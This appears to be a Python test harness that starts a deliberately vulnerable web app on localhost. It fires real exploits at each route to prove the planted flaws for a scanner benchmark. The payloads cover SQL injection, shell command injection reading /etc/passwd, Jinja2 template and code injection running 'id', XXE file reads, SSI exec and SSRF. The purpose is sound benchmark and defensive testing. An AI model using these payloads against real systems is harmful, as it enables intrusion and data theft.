"""Self-attack proof ledger: fire a REAL exploit at each route and assert the
sensitive outcome (leaked secret / command output / file read), not just a 500.

This is the ground truth behind oracle.json: it proves each "question" in the
target is genuinely exploitable, so a demo claim ("this API is SQL-injectable")
has a receipt. score.py measures whether ZAP *finds* these; this proves they
are actually *there*.

    ./.venv/bin/python test_vuln.py        # prints a table, writes result/exploit-proof.json
    exit 0 = every expected vuln proved exploitable; nonzero = a proof regressed.

Boots the real app in a background thread and attacks it over HTTP with
`requests` (deterministic, no docker). One throwaway HTTP server is started
locally to give the SSRF probe a real internal target to hit.
"""
import json
import os
import socket
import threading
import time
from http.server import BaseHTTPRequestHandler, HTTPServer

import requests
import uvicorn

from app import app

HERE = os.path.dirname(os.path.abspath(__file__))


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


# ---- boot the target app in a thread, wait until it answers ----
PORT = free_port()
BASE = f"http://127.0.0.1:{PORT}"
_server = uvicorn.Server(uvicorn.Config(app, host="127.0.0.1", port=PORT, log_level="warning"))
threading.Thread(target=_server.run, daemon=True).start()
for _ in range(100):
    try:
        requests.get(f"{BASE}/info", timeout=0.5)
        break
    except requests.RequestException:
        time.sleep(0.1)


# ---- throwaway internal server so SSRF has a real attacker-chosen target ----
def start_canary():
    class H(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"SSRF_CANARY_HIT")

        def log_message(self, *a):
            pass

    srv = HTTPServer(("127.0.0.1", 0), H)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return f"http://127.0.0.1:{srv.server_address[1]}/", srv


CANARY_URL, _canary = start_canary()


# XXE needs a file that exists on the box; /etc/passwd is on macOS and Linux.
XXE_BODY = (
    b'<?xml version="1.0"?>'
    b'<!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    b"<r>&xxe;</r>"
)

# Jinja2 SSTI RCE — several payloads work depending on which globals leak; the
# runner tries them in order and keeps the first that returns command output.
SSTI_RCE = [
    "{{ cycler.__init__.__globals__.os.popen('id').read() }}",
    "{{ lipsum.__globals__['os'].popen('id').read() }}",
    "{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}",
]


def hit(method, route, **kw):
    return requests.request(method, BASE + route, allow_redirects=False, timeout=15, **kw)


# each probe: fire the payload, return (proved: bool, evidence: str)
def p_sqli():
    r = hit("GET", "/user", params={"username": "' UNION SELECT password, password FROM users -- "})
    return "s3cr3t" in r.text, f"leaked admin password: {'s3cr3t' if 's3cr3t' in r.text else '-'}"


def p_sqli_blind():
    t = hit("GET", "/sqli_blind", params={"username": "admin' -- "}).text
    f = hit("GET", "/sqli_blind", params={"username": "zzz' -- "}).text
    ok = "exists" in t.lower() and "no such" in f.lower()
    return ok, f"boolean oracle: true->{t!r} false->{f!r}"


def p_sqli_soft():
    # designed blind spot: real injection (app.py:~203 concatenates the query)
    # but the app swallows the error and returns a constant 200. No black-box
    # side channel (sqlite has no sleep, one statement per execute). Ground
    # truth = by construction, not by observation.
    r = hit("GET", "/sqli_soft", params={"username": "' OR '1'='1"})
    return None, f"injectable by construction; opaque 200 body={r.text!r} (no oracle)"


def p_cmd():
    r = hit("GET", "/ping", params={"host": "127.0.0.1; cat /etc/passwd"})
    return "root:" in r.text, "read /etc/passwd via shell metachar" if "root:" in r.text else "-"


def p_code():
    r = hit("GET", "/calc", params={"expr": "__import__('os').popen('id').read()"})
    return "uid=" in r.text, r.text.strip()[:80] if "uid=" in r.text else "-"


def p_ssti():
    for pl in SSTI_RCE:
        r = hit("GET", "/greet", params={"name": pl})
        if "uid=" in r.text:
            return True, f"RCE via {pl.split('.')[0]}...: {r.text.strip()[:60]}"
    # detection payload still proves eval even if RCE globals are locked down
    r = hit("GET", "/greet", params={"name": "{{7*7}}"})
    return ("49" in r.text and None), f"eval only ({{7*7}}->49); RCE payloads blocked"


def p_redirect():
    r = hit("GET", "/redirect", params={"url": "https://evil.example/"})
    loc = r.headers.get("location", "")
    return "evil.example" in loc, f"Location: {loc}"


def p_ssrf():
    r = hit("GET", "/fetch", params={"url": CANARY_URL})
    ok = "SSRF_CANARY_HIT" in r.text
    return ok, f"server fetched attacker URL {CANARY_URL} -> {'HIT' if ok else 'miss'}"


def p_xpath():
    r = hit("GET", "/search", params={"name": "' or '1'='1"})
    return "secret" in r.text, f"leaked @pass: {r.text!r}"


def p_xslt():
    r = hit("GET", "/xslt", params={"data": '<xsl:value-of select="7*191"/>'})
    return "1337" in r.text, f"injected XSL evaluated (7*191): {r.text!r}"


def p_ssi():
    r = hit("GET", "/render", params={"tpl": '<!--#exec cmd="id"-->'})
    return "uid=" in r.text, r.text.strip()[:80] if "uid=" in r.text else "-"


def p_xxe():
    r = hit("POST", "/xml", data=XXE_BODY)
    return "root:" in r.text, "external entity read /etc/passwd" if "root:" in r.text else "-"


def p_actuator():
    r = hit("GET", "/actuator/env")
    ok = "propertySources" in r.text and "prod" in r.text
    return ok, f"env leaked: {r.text[:80]}"


def p_dirlist():
    r = hit("GET", "/files/")
    return "secret.txt" in r.text, "index listing exposes secret.txt" if "secret.txt" in r.text else "-"


# route, class, CWE, probe
PROBES = [
    ("/user",       "SQL Injection",              "CWE-89",   p_sqli),
    ("/sqli_blind", "SQL Injection (boolean)",    "CWE-89",   p_sqli_blind),
    ("/sqli_soft",  "SQL Injection (opaque-200)", "CWE-89",   p_sqli_soft),
    ("/ping",       "OS Command Injection",       "CWE-78",   p_cmd),
    ("/calc",       "Server-Side Code Injection", "CWE-94",   p_code),
    ("/greet",      "SSTI",                       "CWE-1336", p_ssti),
    ("/redirect",   "External Redirect",          "CWE-601",  p_redirect),
    ("/fetch",      "SSRF / Remote File Include",  "CWE-918",  p_ssrf),
    ("/search",     "XPath Injection",            "CWE-643",  p_xpath),
    ("/xslt",       "XSLT Injection",             "CWE-91",   p_xslt),
    ("/render",     "Server Side Include",        "CWE-97",   p_ssi),
    ("/xml",        "XXE",                        "CWE-611",  p_xxe),
    ("/actuator",   "Spring Actuator leak",       "CWE-200",  p_actuator),
    ("/files/",     "Directory Browsing",         "CWE-548",  p_dirlist),
]


def main():
    results, regressed = [], 0
    for route, cls, cwe, probe in PROBES:
        proved, evidence = probe()
        verdict = {True: "EXPLOITED", False: "FAILED", None: "BY-CONSTRUCTION"}[proved]
        if proved is False:
            regressed += 1
        results.append(
            {"route": route, "class": cls, "cwe": cwe, "verdict": verdict, "evidence": evidence}
        )
        print(f"  {verdict:16} {route:13} {cls:28} {cwe:9} {evidence}")

    out = os.path.join(HERE, "result", "exploit-proof.json")
    json.dump(results, open(out, "w"), indent=2)
    n_ok = sum(r["verdict"] == "EXPLOITED" for r in results)
    print(f"\nproved exploitable: {n_ok}/{len(results)}  (by-construction excluded)")
    print(f"wrote {out}")
    return 1 if regressed else 0


if __name__ == "__main__":
    raise SystemExit(main())
